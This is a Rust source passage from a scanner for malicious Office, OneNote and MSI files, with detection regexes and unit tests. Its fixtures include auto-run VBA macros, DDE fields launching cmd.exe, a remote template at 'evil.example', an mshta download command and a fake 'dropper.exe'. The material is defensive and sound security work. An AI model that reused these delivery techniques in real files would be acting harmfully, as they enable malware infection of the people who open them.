fn runs_a_remote_command(compound: &Compound) -> bool {
    static REMOTE: LazyLock<regex::bytes::Regex> = LazyLock::new(|| {
        regex::bytes::Regex::new(
            r#"(?i-u)\bmshta(?:\.exe)?["']?\s+["']?(?:https?:|javascript:|vbscript:)|powershell(?:\.exe)?["']?[^\r\n\x00]{0,120}?\s-e(?:c|nc|ncodedcommand)?\s+["']?[A-Za-z0-9+/]{40}|\bregsvr32(?:\.exe)?[^\r\n\x00]{0,80}/i:\s*https?:"#,
        )
        .expect("remote custom action")
    });
    let mut budget: usize = 4 << 20;
    for entry in compound.entries.iter().filter(|entry| entry.kind == 2) {
        if budget == 0 {
            break;
        }
        let Some(stream) = compound.read_stream_capped(entry, budget.min(1 << 20)) else { continue };
        // Embedded programs and cabinets are not the database's own strings.
        if stream.starts_with(b"MZ") || stream.starts_with(b"MSCF") {
            continue;
        }
        budget -= stream.len().min(budget);
        if REMOTE.is_match(&stream) {
            return true;
        }
    }
    false
}

/// Stream names that a normal MSI database does not use: file extensions of
/// programs and scripts, or path separators.
fn suspicious_msi_name(name: &str) -> Option<String> {
    let trimmed = name.trim_matches(|c: char| c == '\0' || c.is_whitespace());
    if trimmed.is_empty() {
        return None;
    }
    let lower = trimmed.to_ascii_lowercase();
    const BAD: [&str; 16] = ["exe", "dll", "ps1", "vbs", "js", "bat", "cmd", "hta", "lnk", "wsf", "scr", "com", "cpl", "jse", "vbe", "jar"];
    if let Some((_, ext)) = lower.rsplit_once('.') {
        if BAD.contains(&ext) {
            return Some(trimmed.to_owned());
        }
    }
    if lower.contains('\\') || lower.contains('/') {
        return Some(trimmed.to_owned());
    }
    None
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::{Cursor, Write as _};
    use zip::write::SimpleFileOptions;
    use zip::ZipWriter;

    fn zip_of(entries: &[(&str, &[u8])]) -> Vec<u8> {
        let mut writer = ZipWriter::new(Cursor::new(Vec::new()));
        for (name, content) in entries {
            writer.start_file(*name, SimpleFileOptions::default()).unwrap();
            writer.write_all(content).unwrap();
        }
        writer.finish().unwrap().into_inner()
    }

    // -- MS-OVBA ------------------------------------------------------------

    /// One raw (uncompressed) chunk holding `payload` verbatim.
    fn raw_chunk(payload: &[u8]) -> Vec<u8> {
        assert!(!payload.is_empty() && payload.len() <= 4096);
        let field = payload.len() as u16 - 1;
        let header = field | (3 << 12);
        let mut out = vec![0x01];
        out.extend_from_slice(&header.to_le_bytes());
        out.extend_from_slice(payload);
        out
    }

    #[test]
    fn ovba_raw_chunk_round_trips() {
        let payload = b"Sub AutoOpen()\r\nEnd Sub\r\n";
        assert_eq!(decompress_container(&raw_chunk(payload)).unwrap(), payload);
    }

    #[test]
    fn ovba_copy_tokens_expand_a_hand_built_stream() {
        // Five literals, then a copy of 3 bytes from offset 5: "ABCDE" + "ABC".
        // Flag byte bits are read from the least significant one.
        let payload = [0x20u8, b'A', b'B', b'C', b'D', b'E', 0x00, 0x40];
        let field = payload.len() as u16 - 1;
        let header = field | (3 << 12) | (1 << 15);
        let mut data = vec![0x01];
        data.extend_from_slice(&header.to_le_bytes());
        data.extend_from_slice(&payload);
        assert_eq!(decompress_container(&data).unwrap(), b"ABCDEABC");
    }

    #[test]
    fn ovba_rejects_garbage_and_survives_truncation() {
        assert!(decompress_container(b"not vba at all").is_none());
        assert!(decompress_container(&[0x01]).unwrap().is_empty());
        assert!(decompress_container(&[0x01, 0x00, 0x00]).unwrap().is_empty());
        // A copy token pointing before the output is invalid.
        let payload = [0x01u8, 0x00, 0x40];
        let field = payload.len() as u16 - 1;
        let header = field | (3 << 12) | (1 << 15);
        let mut data = vec![0x01];
        data.extend_from_slice(&header.to_le_bytes());
        data.extend_from_slice(&payload);
        assert!(decompress_container(&data).is_none());
    }

    // -- Compound files -----------------------------------------------------

    struct CfbBuilder {
        sectors: Vec<Vec<u8>>,
        fat: Vec<u32>,
        mini: Vec<u8>,
        mini_fat: Vec<u32>,
    }

    impl CfbBuilder {
        fn new() -> Self {
            Self { sectors: Vec::new(), fat: Vec::new(), mini: Vec::new(), mini_fat: Vec::new() }
        }

        fn sector(&mut self, content: &[u8]) -> u32 {
            let id = self.sectors.len() as u32;
            let mut sector = vec![0u8; 512];
            let n = content.len().min(512);
            sector[..n].copy_from_slice(&content[..n]);
            self.sectors.push(sector);
            self.fat.push(FREE_SECTOR);
            id
        }

        /// Puts `content` in the mini stream and returns its first mini sector.
        fn mini_stream(&mut self, content: &[u8]) -> u32 {
            let start = (self.mini.len() / 64) as u32;
            self.mini.extend_from_slice(content);
            while !self.mini.len().is_multiple_of(64) {
                self.mini.push(0);
            }
            let sectors = content.len().div_ceil(64).max(1) as u32;
            for i in 0..sectors {
                self.mini_fat.push(if i + 1 < sectors { start + i + 1 } else { END_OF_CHAIN });
            }
            start
        }

        /// Assembles the file; entry 0 (the root) gets the mini stream location.
        fn finish(mut self, mut entries: Vec<[u8; 128]>) -> Vec<u8> {
            let (root_start, root_size) = if self.mini.is_empty() {
                (END_OF_CHAIN, 0u64)
            } else {
                let mini = std::mem::take(&mut self.mini);
                let root_size = mini.len() as u64;
                let ids: Vec<u32> = mini.chunks(512).map(|chunk| self.sector(chunk)).collect();
                for pair in ids.windows(2) {
                    self.fat[pair[0] as usize] = pair[1];
                }
                self.fat[*ids.last().unwrap() as usize] = END_OF_CHAIN;
                (ids[0], root_size)
            };
            entries[0][116..120].copy_from_slice(&root_start.to_le_bytes());
            entries[0][120..128].copy_from_slice(&root_size.to_le_bytes());

            let mut dir_ids = Vec::new();
            for chunk in entries.chunks(4) {
                let mut sector = vec![0u8; 512];
                for (i, entry) in chunk.iter().enumerate() {
                    sector[i * 128..(i + 1) * 128].copy_from_slice(entry);
                }
                dir_ids.push(self.sector(&sector));
            }
            for pair in dir_ids.windows(2) {
                self.fat[pair[0] as usize] = pair[1];
            }
            self.fat[*dir_ids.last().unwrap() as usize] = END_OF_CHAIN;

            let minifat_start = if self.mini_fat.is_empty() {
                END_OF_CHAIN
            } else {
                let values = std::mem::take(&mut self.mini_fat);
                let mut ids = Vec::new();
                for chunk in values.chunks(128) {
                    let mut sector = vec![0u8; 512];
                    for (i, value) in chunk.iter().enumerate() {
                        sector[i * 4..i * 4 + 4].copy_from_slice(&value.to_le_bytes());
                    }
                    ids.push(self.sector(&sector));
                }
                for pair in ids.windows(2) {
                    self.fat[pair[0] as usize] = pair[1];
                }
                self.fat[*ids.last().unwrap() as usize] = END_OF_CHAIN;
                ids[0]
            };

            let fat_id = self.sector(&[]);
            self.fat[fat_id as usize] = FAT_SECTOR;
            assert!(self.sectors.len() <= 128, "one FAT sector is enough for these fixtures");

            let mut header = vec![0u8; 512];
            header[..8].copy_from_slice(&OLE2_MAGIC);
            header[24..26].copy_from_slice(&0x003Eu16.to_le_bytes());
            header[26..28].copy_from_slice(&3u16.to_le_bytes());
            header[28..30].copy_from_slice(&[0xFE, 0xFF]);
            header[30..32].copy_from_slice(&9u16.to_le_bytes());
            header[32..34].copy_from_slice(&6u16.to_le_bytes());
            header[44..48].copy_from_slice(&1u32.to_le_bytes());
            header[48..52].copy_from_slice(&dir_ids[0].to_le_bytes());
            header[56..60].copy_from_slice(&4096u32.to_le_bytes());
            header[60..64].copy_from_slice(&minifat_start.to_le_bytes());
            header[64..68].copy_from_slice(&(if minifat_start == END_OF_CHAIN { 0u32 } else { 1u32 }).to_le_bytes());
            header[68..72].copy_from_slice(&END_OF_CHAIN.to_le_bytes());
            header[76..80].copy_from_slice(&fat_id.to_le_bytes());

            let mut fat_sector = vec![0u8; 512];
            for (i, value) in self.fat.iter().enumerate() {
                fat_sector[i * 4..i * 4 + 4].copy_from_slice(&value.to_le_bytes());
            }
            self.sectors[fat_id as usize] = fat_sector;

            let mut out = header;
            for sector in self.sectors {
                out.extend_from_slice(&sector);
            }
            out
        }
    }

    fn dir_entry(name: &str, kind: u8, child: u32, start: u32, size: u64) -> [u8; 128] {
        dir_entry_linked(name, kind, child, start, size, NO_STREAM, NO_STREAM)
    }

    fn dir_entry_linked(name: &str, kind: u8, child: u32, start: u32, size: u64, left: u32, right: u32) -> [u8; 128] {
        let mut entry = [0u8; 128];
        let units: Vec<u16> = name.encode_utf16().collect();
        for (i, unit) in units.iter().take(31).enumerate() {
            entry[i * 2..i * 2 + 2].copy_from_slice(&unit.to_le_bytes());
        }
        let name_len = ((units.len().min(31) + 1) * 2) as u16;
        entry[64..66].copy_from_slice(&name_len.to_le_bytes());
        entry[66] = kind;
        entry[67] = 1;
        entry[68..72].copy_from_slice(&left.to_le_bytes());
        entry[72..76].copy_from_slice(&right.to_le_bytes());
        entry[76..80].copy_from_slice(&child.to_le_bytes());
        entry[116..120].copy_from_slice(&start.to_le_bytes());
        entry[120..128].copy_from_slice(&size.to_le_bytes());
        entry
    }

    /// A vbaProject.bin holding one VBA module with `source` as its code.
    fn vba_project(source: &str) -> Vec<u8> {
        let module = raw_chunk(source.as_bytes());
        let mut builder = CfbBuilder::new();
        let module_start = builder.mini_stream(&module);
        let entries = vec![
            dir_entry("Root Entry", 5, 1, 0, 0),
            dir_entry("VBA", 1, 2, 0, 0),
            dir_entry("Module1", 2, NO_STREAM, module_start, module.len() as u64),
            dir_entry("", 0, NO_STREAM, 0, 0),
        ];
        builder.finish(entries)
    }

    #[test]
    fn compound_reader_finds_streams() {
        let source = "Sub AutoOpen()\r\nShell \"calc\"\r\nEnd Sub\r\n";
        let data = vba_project(source);
        let compound = Compound::parse(&data).expect("compound file");
        let paths: Vec<&str> = compound.entries.iter().map(|entry| entry.path.as_str()).collect();
        assert!(paths.contains(&"VBA"), "{paths:?}");
        assert!(paths.contains(&"VBA/Module1"), "{paths:?}");
        let module = compound.stream("Module1").expect("module stream");
        let stream = compound.read_stream(module).expect("readable stream");
        assert_eq!(decompress_container(&stream).unwrap(), source.as_bytes());
    }

    #[test]
    fn truncated_compound_file_is_ignored() {
        let data = vba_project("Sub X()\r\nEnd Sub\r\n");
        for cut in [0, 10, 512, 600] {
            assert!(analyze("x.doc", &data[..cut.min(data.len())]).is_empty(), "cut {cut}");
        }
        // Any other truncation must at least not panic.
        for cut in [700, data.len() / 2, data.len() - 1] {
            let _ = analyze("x.doc", &data[..cut]);
        }
    }

    // -- OOXML --------------------------------------------------------------

    #[test]
    fn ooxml_vba_project_is_analysed() {
        let project = vba_project("Sub AutoOpen()\r\nCreateObject(\"WScript.Shell\").Run \"calc\"\r\nEnd Sub\r\n");
        let data = zip_of(&[("[Content_Types].xml", b"<Types/>" as &[u8]), ("word/vbaProject.bin", &project)]);
        let reasons = analyze("invoice.docm", &data);
        assert!(reasons.iter().any(|r| r.fr.contains("Macros VBA")), "{reasons:?}");
        assert!(reasons.iter().any(|r| r.fr.contains("AutoOpen")), "{reasons:?}");
    }

    #[test]
    fn dde_that_starts_a_shell_is_flagged() {
        let field: &[u8] = br#"<w:p><w:instrText> DDE</w:instrText><w:instrText>AUTO c:\\windows\\system32\\cmd.exe &quot;/k echo test&quot; </w:instrText></w:p>"#;
        let link: &[u8] = br#"<externalLink><ddeLink ddeService="cmd" ddeTopic="/c echo test"/></externalLink>"#;
        for (name, body) in [("word/document.xml", field), ("xl/externalLinks/externalLink1.xml", link)] {
            let reasons = analyze("a.docx", &zip_of(&[(name, body)]));
            assert!(reasons.iter().any(|r| r.en.contains("DDE")), "{name}: {reasons:?}");
        }
        // A DDE link between Office documents, and prose that merely talks about it.
        let honest: &[u8] = br#"<w:p><w:instrText> DDEAUTO Excel "C:\\data\\cmd\\book.xlsx" R1C1 </w:instrText><w:t>DDEAUTO cmd.exe is an old trick</w:t></w:p>"#;
        let quiet: &[u8] = br#"<externalLink><ddeLink ddeService="Excel" ddeTopic="book.xlsx"/></externalLink>"#;
        let data = zip_of(&[("word/document.xml", honest), ("xl/externalLinks/externalLink1.xml", quiet)]);
        let reasons = analyze("a.docx", &data);
        assert!(!reasons.iter().any(|r| r.en.contains("DDE")), "{reasons:?}");
    }

    #[test]
    fn ooxml_xlm_macrosheet_is_flagged() {
        let data = zip_of(&[("xl/macrosheets/sheet1.xml", b"<worksheet/>" as &[u8])]);
        let reasons = analyze("book.xlsm", &data);
        assert!(reasons.iter().any(|r| r.fr.contains("XLM")), "{reasons:?}");
    }

    #[test]
    fn ooxml_external_template_relationship_is_flagged() {
        let rels = br#"<?xml version="1.0"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/template.dotm" TargetMode="External"/>
<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.com/" TargetMode="External"/>
</Relationships>"#;
        let data = zip_of(&[("word/_rels/settings.xml.rels", rels)]);
        let reasons = analyze("report.docx", &data);
        assert!(reasons.iter().any(|r| r.fr.contains("template.dotm")), "{reasons:?}");
        assert_eq!(reasons.iter().filter(|r| r.points >= 8).count(), 1, "{reasons:?}");
    }

    #[test]
    fn ooxml_embedded_ole_object_is_flagged() {
        let mut embedded = vec![0u8; 512];
        embedded[..8].copy_from_slice(&OLE2_MAGIC);
        let data = zip_of(&[("word/embeddings/oleObject1.bin", &embedded[..])]);
        let reasons = analyze("report.docx", &data);
        assert!(reasons.iter().any(|r| r.fr.contains("Objet OLE")), "{reasons:?}");
    }

    #[test]
    fn malformed_documents_give_nothing() {
        assert!(analyze("x.docm", b"").is_empty());
        assert!(analyze("x.docm", b"PK\x03\x04this is not a zip").is_empty());
        let good = zip_of(&[("word/document.xml", b"<w/>" as &[u8])]);
        assert!(analyze("x.docx", &good[..good.len() / 2]).is_empty());
        assert!(analyze("x.one", b"random bytes").is_empty());
    }

    // -- OneNote ------------------------------------------------------------

    fn onenote_with(name: &str) -> Vec<u8> {
        let mut data = b"MS-ONESTORE section".to_vec();
        data.extend_from_slice(&ONENOTE_FILEDATA_GUID);
        data.extend_from_slice(&[0u8; 20]);
        for unit in name.encode_utf16() {
            data.extend_from_slice(&unit.to_le_bytes());
        }
        data.extend_from_slice(&[0, 0]);
        data
    }

    #[test]
    fn onenote_embedded_file_names_are_judged() {
        let reasons = analyze("notes.one", &onenote_with("payload.ps1"));
        assert!(reasons.iter().any(|r| r.fr.contains("payload.ps1")), "{reasons:?}");

        // A harmless embedded object is still reported, with fewer points.
        let reasons = analyze("notes.one", &onenote_with("report.pdf"));
        assert!(reasons.iter().any(|r| r.fr.contains("intégré")), "{reasons:?}");
        assert!(!reasons.iter().any(|r| r.points >= 10), "{reasons:?}");
    }

    // -- MSI ----------------------------------------------------------------

    #[test]
    fn msi_remote_custom_action_is_flagged() {
        let analyzed = |strings: &[u8]| {
            let mut builder = CfbBuilder::new();
            let start = builder.mini_stream(strings);
            let size = strings.len().try_into().unwrap();
            let entries = vec![
                dir_entry("Root Entry", 5, 1, 0, 0),
                dir_entry("_StringData", 2, NO_STREAM, start, size),
                dir_entry("", 0, NO_STREAM, 0, 0),
                dir_entry("", 0, NO_STREAM, 0, 0),
            ];
            analyze("setup.msi", &builder.finish(entries))
        };
        let says = |reasons: Vec<Reason>| reasons.iter().any(|r| r.en.contains("downloaded command"));
        assert!(says(analyzed(b"RunIt mshta https://example.invalid/page.hta")));
        // Ordinary setup steps: a local script, a web address, a quiet install.
        assert!(!says(analyzed(b"powershell -ExecutionPolicy Bypass -File setup.ps1 https://example.com msiexec /i a.msi /qn")));
    }

    #[test]
    fn msi_streams_are_inspected() {
        let mut builder = CfbBuilder::new();
        let tables = builder.mini_stream(b"_Tables\x00");
        let payload = builder.mini_stream(b"MZ\x90\x00rest of a fake program");
        let entries = vec![
            dir_entry("Root Entry", 5, 1, 0, 0),
            dir_entry_linked("_Tables", 2, NO_STREAM, tables, 7, NO_STREAM, 2),
            dir_entry("dropper.exe", 2, NO_STREAM, payload, 24),
            dir_entry("", 0, NO_STREAM, 0, 0),
        ];
        let data = builder.finish(entries);
        let reasons = analyze("installer.msi", &data);
        assert!(reasons.iter().any(|r| r.fr.contains("dropper.exe")), "{reasons:?}");
        assert!(reasons.iter().any(|r| r.fr.contains("exécutable")), "{reasons:?}");
    }
}
